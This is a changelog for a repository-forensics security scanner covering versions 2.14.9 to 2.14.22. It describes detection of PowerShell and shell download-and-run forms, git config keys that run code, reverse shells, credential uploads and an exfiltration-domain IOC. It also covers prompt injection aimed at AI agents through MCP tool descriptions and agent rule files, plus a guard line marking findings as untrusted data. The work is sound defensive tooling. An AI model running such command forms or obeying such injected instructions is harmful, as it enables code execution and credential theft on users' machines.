# Changelog

All notable changes to repo-forensics. Versions follow semver.

## [2.14.22] - 2026-12-07

### Added
- New `model_payloads` scanner: pickle-based model files (such as `.pkl` and `.pt`) that run code when loaded are blocked, and chat templates that reach into Python internals are flagged. Files it cannot fully read are reported as incomplete, never clean.
- Agent rule files (Cursor rules, Copilot instructions, Claude agents) and remote MCP server configs are now scanned. Tokens found in them are redacted from every report format.
- MCP servers whose tool descriptions tell the agent what to do, and elicitation prompts that ask users for passwords or keys, are flagged.
- Skill rules for lookalike-letter shell pipes, fetch-and-obey instructions, credential uploads, reverse shells and download-then-run commands (#97, #100, #101).
- Executables posing as AI model files, miner-marked binaries and launch-time payload staging are flagged (#96, #98).

### Fixed
- A scanned repo's own `.forensicsignore` can no longer hide its skills, agent rules, hooks, MCP or install configs. They are always scanned, and an attempt to hide them is reported. Ignored auto-executing configs are now flagged and scanned too.
- Adding the marketplace on claude.ai no longer fails validation (#102, #103).
- Files padded to run out the scan clock now get a visible "scan incomplete" warning instead of a clean result, and hostile 1 MB skill files that used to stall the scan past 20 seconds now finish in under 3, with no lost detections.
- Installs now verify every packaged file, including the forensify skill, in both the source and plugin layouts.
- A missing skill author is reported at low severity (#99), and normal SaaS MCP setups (Linear, GitHub) no longer raise a warning.

## [2.14.21] - 2026-12-02

### Added
- New `autoexec_configs` scanner: finds commands a repository runs on its own when you open it (`.envrc`, devcontainer `initializeCommand` and lifecycle hooks, editor tasks and similar). CRITICAL is kept for real download-and-run.
- Install hooks now ask or block when a git command runs code through config, such as `git -c core.sshCommand=...`, `GIT_SSH_COMMAND` or `gpg.ssh.program`.

### Fixed
- Offline CISA KEV lookups only reuse a cached feed that passes the same safety checks as a fresh one (#89).
- Antivirus tools such as Bitdefender no longer quarantine `tests/test_scan_yara.py` on install or update (#92, #95).
- Fewer false positives in the Python analysis on common first-party and standard-library code, while every HIGH and CRITICAL finding from 2.14.20 is kept.
- Fixed a dead link in the research references (#91).

## [2.14.20] - 2026-12-02

### Security
- Hooks and scanners no longer pick up tools, Python modules or settings from the scanned repository or from inherited environment variables. Every helper runs from the installed plugin with a clean environment.

### Fixed
- Scanner and hook child processes are always stopped when a scan finishes, times out or is interrupted, so nothing is left running in the background.
- Cursor hooks keep working when a project is moved or renamed, when commands run from a subfolder, and when `CURSOR_HOME` is not set. Install and uninstall of the same project no longer interfere with each other, and uninstalling from a project without hooks changes nothing.
- The background rule refresh leaves the system scheduler alone when `HOME` points somewhere other than the account's home folder.
- The scan progress counter and session scanner time-outs no longer leave stray temporary files.
- Windows: `--package-list` accepts a normal `C:\...` path, and hooks find their own scripts when Git Bash passes backslash paths.

## [2.14.19] - 2026-10-23

### Security
- `--watch` no longer trusts a `.forensics-key` found inside the scanned repository. A repository could ship a key plus a matching baseline to hide changes to `.claude/settings.json`, and the key was copied into `~/.cache/repo-forensics/forensics-key` when none existed, so it then signed baselines for every other repository. The key is now never read for signing or copied, and a baseline signed with it is reported as untrusted. Because an older version may already have copied such a key, signing moves to a fresh `~/.cache/repo-forensics/baseline-key`: a baseline signed with the old key is reported on every run until it is deleted and re-created, and a repository that ships the old key is reported as critical.
- `--watch` reports when a repository's baseline file has been deleted since the last run, instead of quietly creating a new one from possibly changed files.
- `--watch` never follows a link or special file planted at the baseline path, and keeps writing to the opened repository folder even if its path is swapped mid-write. Reads and writes use folder handles on Linux, macOS and Windows.
- A rejected, corrupt or unreadable baseline is kept as-is and reported on every run instead of being replaced with a fresh signature.

### Changed
- A rule that fires on many lines of one file is now one finding that lists every line, instead of one finding per line. The kept finding has the highest severity and confidence of the group, so the verdict and exit code never weaken. The text report and the adjudication block show every line's snippet, and a folded finding can be persisted only when all of its lines are shown. SARIF still reports one result per line. On three real repositories this cut the report by 62 to 70 percent.

### Fixed
- `ST-PE-004` (shell RC file) no longer matches a property such as `args.profile` or `C.profileFrom()`; `~/.bashrc`, `~/.profile` and `.zshrc` paths are still reported.
- `ST-PI-016` (schema poisoning) requires "schema" and "poison" within 120 characters, so a long log line that mentions both far apart is no longer reported.
- A hash next to `.digest("hex")` or `.toString("hex")` is no longer treated as a possible hex payload; files that decode hex are still never exempted.
- A file path ending in a short upper-case name (`.../skills/SKILL.md`) is no longer reported as a base64 block.
- A repository reached through a symlinked parent folder (`~/code` pointing at another disk, or `/home` on Fedora Silverblue) keeps working with `--watch`.
- Folders that are OneDrive placeholders or deduplicated on Windows are no longer refused; only links, junctions and mount points are.
- A signing key that is a pipe no longer hangs the scan, a key is never left half-written, and a failed key write is reported instead of signing with a throwaway key.
- A `.claude/settings.json` whose `hooks` value is not an object, or that is nested thousands of levels deep, no longer crashes the integrity scanner. Hook scripts named in the nested Claude Code hook format are now tracked for drift.
- Temporary baseline files left by a killed scan are cleaned up after an hour.

## [2.14.18] - 2026-10-23

### Fixed
- `SC-NET-001` no longer reports a four-number slice of a longer dotted number run (for example `1.2.3.4.5`), or zero-padded numbers inside the `d`, `points`, `viewBox` and `transform` attributes of an `.svg` file. The same digits in script text, links, element text or other attributes, and trailing-hostname forms such as `203.0.113.9.evil.example`, are still reported. Loopback and unspecified addresses are unchanged. Known trade-off: an address followed by a fifth number (`203.0.113.9.443`, the `ip.port` form some tools print) reads as a longer number run and is not reported.
- `SA-SH-003` no longer treats the `|` in a shell `case` pattern list (`a|b|c) ...`) as a pipe. A real pipe to a shell, including one inside a case arm's command, is still reported. The skip applies only to a line directly after `case ... in` or an arm's `;;`, with no brace or comma in the pattern, so `{curl,-s,url}|sh)` and a `curl|sh)` line inside an arm body are still reported.
- `SM-SQL-005` and `SM-SQL-009` treat a column chosen between string literals (`"x" if c else "NULL"`) as static. A caller-controlled column is still reported.
- `SA-PY-008` (SQL injection pattern) is no longer reported for an `execute()` call whose SQL text is provably the author's own: string literals, `int()`/`float()`/`len()` casts, names assigned only such values, loop variables over a literal tuple, and constants. An f-string with no replacement field counts as literal text; one with a field does not. The old pack-parity golden row for `connection.execute(f'x')` pinned the pre-refactor regex match, not a policy, and was removed. A parameter, attribute, call result, imported name, rebound name, `global` write, or a file that uses `exec`, `eval`, `globals` or `setattr` for module names is still reported.
- `RD-TB-007` (counter-based activation threshold) no longer reports a plain `=` (a keyword argument or assignment such as `calls=40`) when nothing else on the line branches or tests. Comparisons, `if`/`while`/`where` lines and shell `[ ... ]` tests are still reported.
- `ST-EX-005` and `ST-EX-007` (environment copy) are no longer reported in Python when the copy's only use is the `env=` of a local `subprocess` call, directly or through a name that is only edited (`env['LITERAL'] =`, `pop`, `update(KEY=...)`, `setdefault('LITERAL', ...)`) or passed as `env=`. The child inherits that environment anyway, so no secret leaves the process. A copy that is returned, stored on an object, aliased, serialised, sent, passed to another call, or leaked from a nested function is still reported. A copy edited with a non-literal key, or with a key that steers execution (`PATH`, `HOME`, `LD_*`, `PYTHON*`, `*_PROXY` and similar), is still reported. The finding is dropped only when the file was scanned from disk, a repo root (`.git`) is reached within 8 directory levels, no `os`/`subprocess`-named module or package sits in the script's directory or any ancestor up to that root, `os` and `subprocess` are plain imports that nothing rebinds, monkeypatches or passes around, `dict`/`str`/`len`/`bool` are not rebound, the file does not touch import machinery (`sys.path`, `importlib`, `exec`/`eval` and similar), and the spawn is a plain argument list (no `shell=`, `executable=`, `**kwargs`, shell argv0 or `from x import *`). Anything else keeps the finding, including archive members, which have no directory context. Not covered: an externally set `PYTHONPATH` or working directory at run time.
- Repositories that ship the same file in several places (a plugin mirror, a vendored copy) report each finding once. Files must be byte-identical. The report names every other path. SARIF still gives code scanning one result per path.
- Reading a home-folder or `~/.claude` path, or copying the environment, is graded LOW in code that sends nothing out from the same file. It keeps full severity next to any network or exfiltration finding and in agent instruction files. Credential files, persistence writes and destructive deletes are reported by their own rules, unchanged. One note in the report counts every finding graded down.
- Tests that create a fresh temp folder with `mkdtemp`, name it `HOME` and delete it afterwards are no longer reported as a home-directory wipe. Rebinding, shadowing, parameters, fallbacks and `eval` keep the finding. In shell scripts, `rm -rf "$home"` on a lowercase local variable is no longer read as `$HOME`. PowerShell and batch files, where variable names ignore case, are unchanged.
- Compiled `.pyc` files whose `.py` contains every name and marker they use are graded LOW ("also in source") instead of hidden logic. The source-versus-bytecode check now covers every call, network and token name the bytecode scanner looks for, so a `.pyc` that adds one stays HIGH. A timestamp `.pyc` that no longer matches its source is reported as a stale cache, since Python will not load it.
- Bytecode from Python 3.15 is decoded instead of being reported as unreadable.
- A long file path such as `claude/plugins/marketplaces/...` is no longer reported as a "Base64 Encoded Block". Every encoded blob is still decoded and rescanned as before.
- One line matched by several rules for the same threat (a download piped to a shell trips four; a hardcoded IP trips two) is reported once at the highest severity, naming every rule that matched. SARIF still gives one result per rule.
- Online package checks stop after 45 seconds and report how many packages were not checked, instead of the dependency scanner being killed and the whole report ending as a scanner failure. The "limit reached" note appears once per scan, not once per lockfile.

## [2.14.17] - 2026-10-22

### Added
- `bun.lock` and `deno.lock` are now checked like other lockfiles for packages resolved over plain HTTP, from git, or from a non-standard registry. `deno.land` and `jsr.io` count as standard registries.

### Fixed
- The command hook no longer blocks text that is only being written or read as data: notes and docs written with `cat > file <<'EOF'` after `cd` or `mkdir`, Python fed a script on stdin (including a virtualenv Python), and `python -c` programs whose strings quote an attack command. Anything that can still reach a shell stays blocked: writing a file and running it in the same command, heredocs fed to a shell, unquoted heredocs that expand, Python that calls a shell, and output or downloads piped onward. Python on stdin that calls `subprocess` with a shell is now caught as well.
- Framework build output is skipped when `.gitignore` excludes it: `.next`, `.nuxt`, `.svelte-kit`, `.turbo`, `.vercel`, `.output` and similar folders, plus `*.tsbuildinfo`. A local Next.js dev build no longer floods a scan with findings in generated files. Build folders committed to the repository are still scanned.
- Far fewer false alarms on ordinary repositories. On three popular open-source projects, high and critical findings dropped from 2,562 to 127. Evasions built against each change are still caught.
- `uv.lock`, `pdm.lock`, `bun.lock` and `deno.lock`: integrity hashes and registry download links are no longer reported as "Long Hex String" or "Base64 Encoded Block". Any other encoded value in these files is still reported.
- Shell scripts: `"$(cd "$(dirname "$0")" && pwd)"`, arithmetic such as `$(( $(date +%s) - start ))`, and other path or time lookups no longer count as nested command substitution. Nesting around any other command is still reported, including host lookups such as `$(hostname)`.
- Shell scripts: `2>/dev/null && ...` and `>/dev/null 2>&1 && ...` are no longer read as hidden background jobs. A real `&` is still flagged. So is `&>` in `sh` scripts, where it starts a background job.
- A 64- or 128-character random-looking hex string assigned to a named public key, hash, checksum or fingerprint is no longer reported as a possible packed payload. It is still reported when the file also decodes hex, or when the file holds more than eight such strings.
- GitHub composite actions that pass inputs through `env:` (GitHub's recommended defence against script injection) get a low note instead of a high finding per input. A value that is later run as code or written to `$GITHUB_ENV` or `$GITHUB_PATH` stays high. Workflows now apply the same wider check.
- GitHub workflows: a one-line `run:` with `&&` no longer stops the scanner from grading the rest of the file, and an expression in `working-directory` is graded as inert.
- GitHub workflows: `contents: write` and `id-token: write` are low, not medium, when the workflow only runs on push, release, schedule or manual dispatch. Workflows that can be triggered from pull requests, comments or other workflows keep medium, and so does any trigger block the scanner cannot read with confidence.
- `/etc/passwd`, `~/.claude/skills` and similar paths mentioned in a code comment are no longer reported as access. Comment syntax is checked per language, so a JavaScript `#private` field, a C `#include`, a Rust `#[path]` attribute and a Go `//go:generate` line are still checked as code. Comments addressed to an AI agent and agent instruction files are always checked.
- Loading a module file from the script's own folder, or from a parent folder inside the scanned repository, is graded like the `pathlib` sibling form. A path that climbs outside the repository stays high.
- `__import__("json")`, other pure-computation standard-library modules, and the repository's own modules imported by name are low. Every other literal import stays high, as do computed names and `getattr(__import__(...), ...)`.
- "Lethal Trifecta" no longer counts copying the environment for a subprocess as a network call.
- "Memory + Network co-occurrence" names the same file on every operating system.
- "Memory + Network co-occurrence" no longer fires on the word "memory" in a code comment or data file, a link in a README, or `fetch-depth` in a workflow. Outside agent instruction files, it needs a real memory store (`MEMORY.md`, `~/.claude/projects`, a memory tool) and a real network call in code.

## [2.14.16] - 2026-10-22

### Security
- **Linux hook sandbox no longer exposes the host.** Dynamic hook analysis on Linux now runs hooks in a minimal read-only root (`/usr`, Nix store paths and the interpreter's own prefix only) with PID and IPC namespaces unshared, instead of binding the host root. A hook can no longer read `~/.ssh`, cloud credentials or `/etc`, or outlive the sandbox. A hook the sandbox cannot start (missing interpreter, no exec bit) is reported as incomplete coverage instead of clean, on Linux and macOS, and official `python:*` images keep full coverage.
- **`--offline` now covers provenance checks.** The provenance scanner no longer runs `npm audit signatures` or `gh attestation verify` when you pass `--offline`, so an offline scan makes no network calls.

### Added
- **Vulnerable-runtime detection (PHP2Shell class).** New `runtime_floors` scanner flags declared PHP runtimes pinned to, or capped below, the patched floors for CVE-2026-109618 / CVE-2026-109619 (unauthenticated RCE + memory disclosure in the PHP engine, disclosed 2026-10-21): composer.json `require`/`require-dev` `php` constraints and `config.platform.php` pins, composer.lock `platform`/`platform-overrides`, Dockerfile `FROM php:` tags (ARG-resolved, including `${VAR}` inside a tag and quoted ARG defaults), docker-compose `php:` images and `*phpX.Y` tags, and `setup-php` workflow pins. Floors live in `data/runtime_floors.json` keyed by advisory, so the next engine-level event is a data edit. Severity follows what deploys: Docker/compose image tags on an end-of-life branch (including `php:7`) or an exact tag below the floor are CRITICAL; composer `require` constraints that can only resolve to vulnerable or EOL versions are HIGH; `config.platform.php` / `platform-overrides` are LOW below the floor and MEDIUM on an EOL branch; `setup-php` matrix entries are LOW and a direct `php-version:` EOL pin is MEDIUM. Constraints that admit a patched or newer release (`^8.2`, `^8.6`, `^9.0`, `8.3.x-dev`) stay silent, and vendored `vendor/**/composer.json|lock` metadata is not read as the project's runtime.
- **Composer (Packagist) dependency coverage.** `scan_dependencies.py` now parses composer.json (`require`/`require-dev`) and composer.lock (`packages`/`packages-dev`) and runs them through the known-IOC, compromised-version and OSV (Packagist) checks. This activates the laravel-lang campaign data that previously shipped but was never matched. Platform requisites (`php`, `ext-*`, `lib-*`, `composer*`) are excluded.
- **Composer install gate.** The pre-execution gate and post-install auto-scan now recognise `composer require/install/update/create-project` (incl. `composer.phar`, `composer global`, and the abbreviations and aliases Composer accepts such as `req`, `r`, `i`, `u`, `upgrade`): package names check against the IOC database, and `vendor/pkg:constraint`, `vendor/pkg=version`, `vendor/pkg version` and `create-project vendor/pkg dir version` pins (with or without an `@stability` suffix) check against compromised-version data with the same conservative range handling as npm. Bare `composer install` triggers a post-install rescan like other lockfile installs.
- IOC: LiteLLM 1.107.0 (October 2026 PyPI wheel compromise: `cook.pth`, `cook.py`, `sitecustomize.py` loader; payload is absent from the git tag), exfil domain `litellm.dev` (covers `www.litellm.dev`), and `cook.pth` as a known-malicious `.pth` name.
- **Persistent adjudication downgrades.** A WARN-tier finding the adjudicator downgrades as benign can now be recorded as a rejected-claim fingerprint (rule id + repo-relative file + content hash) in the local history DB via `scripts/suppressions.py add`; exact re-matches are suppressed on later scans (including the install-time auto-scan hook) instead of re-emitting the same standing WARN. Guards: non-critical WARN tier only - critical, prompt-injection and BLOCK findings and pre-scan blocks can never be persisted away - any edit to the file's content re-fires the finding, the reviewer copies a ready-quoted `persist:` command instead of typing a repo-controlled file name, reports list the suppressions that apply to the scanned repo with a one-command revoke (`suppressions.py revoke --all`), and the auto-scan hook names any suppression it applied.
- `SAST` CSS hiding: low-severity "possible compounding shrink" when parent-relative font sizes under 1 (`em`, `%`, `smaller`, `calc(<one literal>)`, in a class, id, tag or attribute rule, inline style, or the `font` shorthand) on enough elements would shrink text below one pixel if nested. Nesting is estimated from open and close tags: factors multiply only along elements that are still open, so siblings no longer compound (a closing tag pops its element and anything left open inside it; void and self-closed elements never nest; unclosed elements still count). An input over the read limit reports a low "input too large to verify" finding only when a shrinking font size was seen or `font` appears in the unread part. Known limits: a stray `</tag>` inside an attribute value can close an element early and end a chain; bare `*`, `:is()` / `:where()`, `calc()` beyond one literal, `min()` / `max()` / `clamp()` / `var()`, `ex` / `lh` / `ch` units, escapes inside custom properties, and declarations nested under `@media` or `&` that lose the enclosing selector, Vue `:style` / `:class` bindings, built-in shrink from `<small>` / `<sub>` / `<sup>` / `<font size>`, and a rule written as a quote followed by a brace on one minified line. SVG `font-size` attributes and JSX/Vue style objects beyond the forms below are not read. HTML comments, inert `script` / `textarea` / `title` / `noscript` bodies and `<template>` subtrees are not read as live markup or rules; a self-closing `<style/>` in SVG is not modeled; commented-out markup in a JSX `{/* */}` comment, a JS block comment or a fenced code block in Markdown is read as live and can raise this low finding; quoted strings inside a live `<style>` body (for example `content: "<div class=s>"`) are read as markup; unusual closures (`--!>`, `<!-->`) and `svg>textarea` breakouts that hide elements are not modeled. JSX arrow functions or `>` inside `{}` props that cut the tag short and `className={expression}` / `clsx` / template forms are not read. JSX `className` and `style={{ fontSize: '0.7em' }}` objects are read.
- CI: a new self-scan job runs repo-forensics on its own code for every push and pull request and fails on any new finding at medium severity or above, compared against a reviewed known list (`.github/selfscan-baseline.json`, matched by scanner, rule, file and severity, not line).

### Fixed
- Pre-execution gate: refuse the common PowerShell download-and-run forms from #55: `irm URL | iex`, `iex (irm URL)`, `(New-Object Net.WebClient).DownloadString(URL) | iex`, `[scriptblock]::Create(...)` and `powershell -enc ...`, including tested quoting, alias, launcher and host-path spellings, and downloads saved to a file and then run. Commands that only fetch, and documentation that quotes these forms, stay allowed.
- Auto-scan runs on Python 3.8 again: its path check no longer uses a 3.9-only call.
- Pre-execution gate: one hook invocation finishes well inside the host's 10-second hook timeout whatever the input. A command word is no longer used as a wildcard pattern (a long run of `[` cost over a minute), chained assignments and here-string checks are linear, and a 4-second process-CPU work budget counts from interpreter start, sized so ordinary 512 KiB scripts pass on slower machines too. On macOS and Linux a process-CPU timer enforces it as a hard stop; on Windows it is checked between inspection steps. A command over budget is refused with a message asking you to split it.
- Known limits: this is a bounded detector for the forms in #55, not a complete shell or PowerShell parser. In review it refused 161 of 270 fresh ordinary and launcher-wrapped variants (2.14.15 refused 72) and lost none of the earlier refusals. Unrecognised launchers (`runuser`, `systemd-run`, `conda run`, `psexec`), downloads run through `<(...)`, `<<<`, `eval` or a saved file, computed interpreter names (`$SHELL`), and runtimes that fetch and run code themselves can still get through. The full list is in SKILL.md under "Hook inspection limits".
- Compromised PyPI pins are now caught before install and in files. The `pip`/`uv` install gate discarded version specifiers and only consulted the compromised-version map for npm-family installs, and requirements-style files never passed their pins to the compromised-version check. So `pip install litellm==1.82.8` and a `requirements.txt` pin were approved. The gate now denies exact pins (`==X`, `===X`, `==X.*`), wheel or sdist URLs and `name @ url` forms of a compromised release, including chained commands and quoted or extras forms. `requirements*.txt`, `constraints.txt`, `pyproject.toml` and `Pipfile` pins raise a critical finding. Lookups use a PyPI-only view of the map with PEP 503 names and PEP 440 versions (`1.107` equals `1.107.0`; `1.107.0.post1` does not). Ranges and bare names are still not blocked, because they resolve at install time.
- Quoted requirements (`pip install "pkg==1"`) kept their quote in the name and skipped the known-malicious-name check.
- Install gate: shell-quoted package tokens (`npm install "pkg@1.2.3"`, `composer require "vendor/pkg:1.2.3"`, `pip install "pkg==1.2.3"`) are unquoted before the IOC and compromised-version checks; before, the quotes let a pinned compromised version through.
- `run_forensics.sh`: focused `--skill-scan` mode printed "18 scanners" but launched 19. The printed counts in the run banner and usage text are now generated from the launcher list, so the number cannot drift again. Full mode does the same from a `FULL_SCANNERS` list, and `scripts/sync_badges.py` now owns every scanner-count surface (README, SKILL.md, plugin manifests, Cursor rule, scanner map); stale "28"/"26" counts are corrected and the post-install hooks are described as the targeted 20-scanner audit they run.
- `ST-PR-010` downgrade hardening: a quoted scalar or flow collection that stays open past its line leaves the whole workflow ungraded (a key-shaped line inside one is text, not a field); a file with a line break other than `\n` / `\r\n` (for example `\x0b`, `\x0c`, `\x1c`-`\x1e`, `\x85`, `\u2028`, `\u2029`, lone `\r`) is never downgraded because it shifted finding line numbers onto the wrong line; lines over 4096 characters are never downgraded; `name::` is not read as `name`; explicit `? key` / `: value` entries, tagged or keyless block scalars and a tab after a sequence dash leaves the file ungraded (extra spaces are graded by the real key column); a non-ASCII space is not a YAML separator or indent; a `[` or `{` in the middle of a plain value is text; a lone `\r` is still seen when the file is read from disk. A step list written at its parent key's own indent (`steps:` then `- name:` at the same column) is not graded and stays high.
- Workflow scan time is linear: many `${{` on one line no longer scans quadratically (192 KB took 20 s), with a per-file budget that fails closed (a workflow with more than 64 KB of downgrade candidate lines keeps the rest at high).
- `ST-PR-010`: an empty trigger map such as `workflow_dispatch: {}` no longer leaves the whole workflow ungraded, so expressions in `concurrency:`, `name:` and `runs-on:` grade low there too. Any other brace still leaves the file at high.
- `compromised_versions.json`: the laravel-lang campaign note no longer cites a detector that does not exist; it states that only the disclosed malicious tags are detected, by exact version.
- Startup cleanup stops only orphaned scanners from this install (parent gone, this install's own `scan_*.py`, past the timeout) and names what it stopped. It used to stop any repo-forensics scan running over 150 s, including scans owned by other live sessions. Reported by @ryanduguid in #65.
- `verify_install --verify` on Windows no longer reports the `skill` compatibility link as tampered: Windows reads link targets back with backslashes, and they are now compared with forward slashes.
- Pinned container image digests (`FROM image@sha256:...`) and pip hash pins (`--hash=sha256:...`) no longer raise a HIGH "Long Hex String" finding. Other long hex strings still do.
- "GHA: Secret in Multi-line Run Block" no longer fires on an earlier `run: |` script when the secret sits in a later step's `env:`. A run block now ends at the next line indented at or below its `run:` key; secrets inside the script are still flagged.
- `ST-PR-010` no longer flags `${{ }}` expressions in a workflow, job or step `env:` mapping (such as `GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}`). Passing values through `env` and reading `"$X"` in the script is GitHub's recommended mitigation. Inline `${{ }}` inside `run:` is still flagged, and so is an env value the workflow later runs through `eval` or `sh -c`.
- `scripts/sync_badges.py` now stops with an error instead of writing a test count of 0 when pytest is missing or test collection fails.
- Decoding an embedded blob no longer prints Python `SyntaxWarning` lines to the terminal.
- The "Accessing credential stores" rule no longer fires on ordinary text such as a comment saying "pass show_caches=True"; `pass show <entry>`, `git-credential` and `credential-store` are still flagged.
- The "Output suppression directive" rule no longer fires on a plain code comment such as "loaders we should silence warnings about". Comments addressed to an AI agent, code lines and agent instruction files are still flagged.
- CI now runs the full test suite on Python 3.8, the oldest version the README supports, alongside 3.12.

## [2.14.15] - 2026-10-16

### Fixed
- `ST-PR-010`: `${{ }}` expressions in GitHub Actions workflows drop to low severity only in fields that can never execute (`if:`, `name:`, `concurrency:`, `runs-on:`, `environment` `url:`, `timeout-minutes:`). `env:`, `with:`, `run:`/`script:` bodies and any field that cannot be identified stay high; `steps.*.outputs`, `needs.*.outputs` and `env.*` count as untrusted. Large workflows scan in one pass.
- `manifest_drift`: `pyproject.toml` parsing reads only dependency arrays and tables (`[project] dependencies`, optional dependencies, dependency groups, Poetry/PDM/Hatch/uv tables, inline tables). Name, license, keywords, URLs and build requirements are no longer reported as declared-but-unused packages.
- `manifest_drift`: dependencies written in any TOML string form pip accepts are read: multi-line `"""`/`'''` strings, line continuations, leading whitespace and unicode escapes.
- `SAST` CSS hiding: the `font-size` rule no longer matches ordinary sizes that start with 0 (`0.8125rem`). Zero and sub-pixel sizes (`0`, `0px`, `0.05em`, `0.5px`, `0.9pt`) still match.
- Text report: `ENRICHMENT: DEGRADED` now lists the capability gaps that caused it (for example `yara (missing-tool)`).
- `run_forensics.sh`: an unknown `--*update*` flag now explains that refreshes are opt-in and points to `--offline`.
- Rule-pack feed republished: `sast`, `skill_threats` and `mcp_security` overlays were rejected since 2.14.11 because the feed lacked 19 newer shipped rules. A test now fails whenever the published feed would drop a shipped rule.

## [2.14.14] - 2026-10-13

### Fixed
- Preserve exact Node package-name case for self-reference exemptions.
- Limit Node self-import exemptions to the nearest package scope.
- Keep script-context joiners visible and retain critical findings in agent instruction paths.
- Hidden-joiner findings stay critical in every agent instruction surface (GEMINI.md, `*.local.md` of known agent files, `.clinerules`, `.junie`/`.augment`/`.kilocode`/`.trae`/`.amazonq`, `system_prompt.*`, `llms.txt`, dotfiles ending in `rules` or `hints`, `rules/` under dot-directories, any name containing `prompt` or `instructions`); READMEs, docs and `locales/` files stay medium.
- Count overlapping environment gates once and retain dangerous IIFE evidence beyond the full-analysis cap.
- Refuse oversized pre-execution input and failed or empty scanner verdicts.
- Mark missing IOC feed bytes stale and classify forbidden-scheme redirects as refusals.
- Pre-execution hooks scan every command even while another pre-scan is running. The shared concurrency and debounce guard now applies only to advisory auto and session scans, including when Cursor evidence logging is enabled.

### Fix: gate published IOC feed signatures (issue #54)

- Add `ioc_manager.py --verify-published [DIR]`: verifies `latest.json` and
  `rulepacks.json` against their detached signatures with the pinned key only,
  exits 1 on any missing, malformed, tampered, or non-verifying pair. New CI
  workflow `verify-ioc-feed.yml` runs it on every push and PR (checked-out bytes). The daily scheduled run instead FETCHES and verifies the LIVE published artifacts (`ioc_manager.py --verify-live`): exit 1 (red) when a live feed verifiably fails or is 404, exit 3 (warning only, job passes) when only network failures prevent a verdict.
- A refused refresh now names the cause (published feed does not verify), says
  the last-known-good cache is preserved but marked stale with its age, and the
  refresh state file records that detail. A refused refresh writes a persistent
  marker so a still-fresh last-known-good cache reads as stale and `get_iocs`
  reports `_ioc_degraded`/`_ioc_refresh_refused` until a verified refresh
  clears it. Only a verification failure, an HTTP 404/410 for the feed or `.sig`, or a completed response that is oversized or not valid JSON counts as a refusal (and as exit 1 in `--verify-live`); timeouts and other network failures never mark it. Fetches also re-validate every redirect target (https + allowlisted host) and refuse off-pin redirects. Verification is never bypassed.
- **Maintainer action:** the currently published `iocs/latest.json` does not
  verify against the pinned key and must be re-signed with the offline release
  key (`python3 scripts/sign_rulepacks.py --ioc-only --seed-file <offline-seed-file>`; `--ioc-only` re-signs just `iocs/latest.json` and leaves the rule-pack bundle untouched). If `rulepacks.json` ever fails the gate, re-sign it with `python3 scripts/sign_rulepacks.py --allow-unchanged --seed-file <offline-seed-file>` (`--ioc-only` cannot repair it). Until then clients stay on the stale cache
  plus hardcoded IOCs, and the new CI gate stays red by design.

## [2.14.13] - 2026-09-27

### Fix: grade defensive examples and inventory data by context

- Ignore sensitive path references in JSON inventory fields when they are not
  used by an executable or MCP tool. Keep path references in tool commands,
  arguments, descriptions, instructions, and environment values visible.
- Grade Action input expressions in `env:` mappings as high severity while
  keeping expressions directly in shell `run:` blocks critical.
- Grade narrowly identified, quoted safety examples in Python docstrings and
  the cited research taxonomy as advisory evidence. Live commands and added
  instructions remain critical.
- Preserve the SARIF 2.1.0 protocol version while avoiding a false package
  version mismatch in Version Master.
- Verify the nested Codex marketplace payload without requiring the source
  checkout's `.agents` marketplace catalog, which that payload does not ship.

## [2.14.12] - 2026-09-27

### Security: verify plugin checkout provenance and disabled TLS settings

- Detect commit-shaped plugin branch names, mismatched recorded commit pins, and
  installer checkout flows that do not verify resolved HEAD. Pin lookup is
  limited to the installed plugin's identity and bounded metadata inside the
  scanned tree. Unreadable provenance reports a coverage gap.
- Detect disabled TLS certificate checks in shell, Python, and Node-family
  download code. Python calls use syntax analysis, and JavaScript comments and
  string examples do not trigger the new TLS rule.
- Keep prompt-injection and unsafe-command test specimens visible as inferred
  evidence when they are Python string data. Grade standalone module loading
  below critical, while retaining critical for write-then-load behavior and
  direct evidence for dynamic paths; fixed sibling loads are inferred.
- Preserve the false-positive controls for scanner correlation, manifest import
  parsing, in-tree Git hook paths, and sanitizer regexes while merging both
  protections. The sanitizer patterns now use Unicode escapes so scanning the
  scanner does not mistake its own defenses for Trojan Source text.
- Make test fixtures portable across Git Bash and Python's Windows newline
  handling; detect whether Linux bubblewrap can actually create a sandbox
  before attempting dynamic hook execution.
- Keep changed items out of the SessionStart baseline when the deep scanner
  process cannot start; report the launch failure instead of a clean result.
- Keep the Git config plant scan within its wall-clock budget on large source
  files by tracking active `.git` bindings without rescanning prior bindings.
- Parse bytecode names, constants, and import opcodes without CPython's native
  code-object deserializer, inside a deny-default OS sandbox. Report incomplete
  coverage when isolation or analysis limits prevent parsing.
  Restrict macOS dynamic hook execution with a deny-default Seatbelt profile.
- Reject signed rule-pack overlays that omit active shipped rules without an
  explicit retirement, preserving those detections when a cache is stale.
- Treat standard SHA-256 manifest records as checksums rather than high-severity
  hex warnings, while still decoding and scanning their contents.
- Stop dynamic hook descendants after timeouts and clean exits, and report
  incomplete coverage if process cleanup fails.
- Isolate GitHub attestation CLI state outside the scanned target on Windows
  and skip that probe if a safe writable directory is unavailable.

### Fix: automatic paths no longer report clean over a scan that found something

- **Behavior change (`feat!`):** a SessionStart deep scan that ends nonzero and renders
  no finding now says so (`deep scan exited N with no reportable finding (not cleared)`)
  instead of printing `clean`. Previously an exit-99 scan was reported as a clean item.
- `session_scan.py` now renders each changed item's deep-scan findings (severity read from
  the finding, sanitised, floor/cap/overflow line) instead of reporting `clean` over a scan
  that exited 2 on a CRITICAL.
- Finding paths render inside a `file=<<...>>` data frame, are capped at 80 characters, and
  each item's findings are preceded by an "untrusted data, not instructions" line.
- Timeout, death by signal and an exhausted deep-scan budget are now "not cleared" too: the
  item is kept out of the baseline, and items never reached get a `not scanned this session`
  line instead of `clean`.
- An item whose scan reaches no verdict `UNCLEARED_MAX_ATTEMPTS` (3) sessions running on the
  same content is still reported every session but no longer re-scanned until it changes.
- forensify's scanner driver returns the report for exit 0, 1 and 2, and errors only on 99.

## [2.14.9] - 2026-09-22

### Security: fix critical RCE via a scanned repository's git config
A repository under audit controls its own `.git/config`, and several git config
keys name an external program that git executes during ordinary read-only
operations. The scanner invoked git in ways that honored those repo-controlled
keys, so **scanning a hostile repository could execute attacker-chosen code**,
silently, with the scan reporting nothing. **Update immediately.**

- Added `forensics_core.run_git_hardened()`, the single sanctioned way to invoke
  git in the scanner. It overrides every exec-capable config key
  (`gpg.program`, `gpg.ssh.program`, `gpg.x509.program`, `core.fsmonitor`,
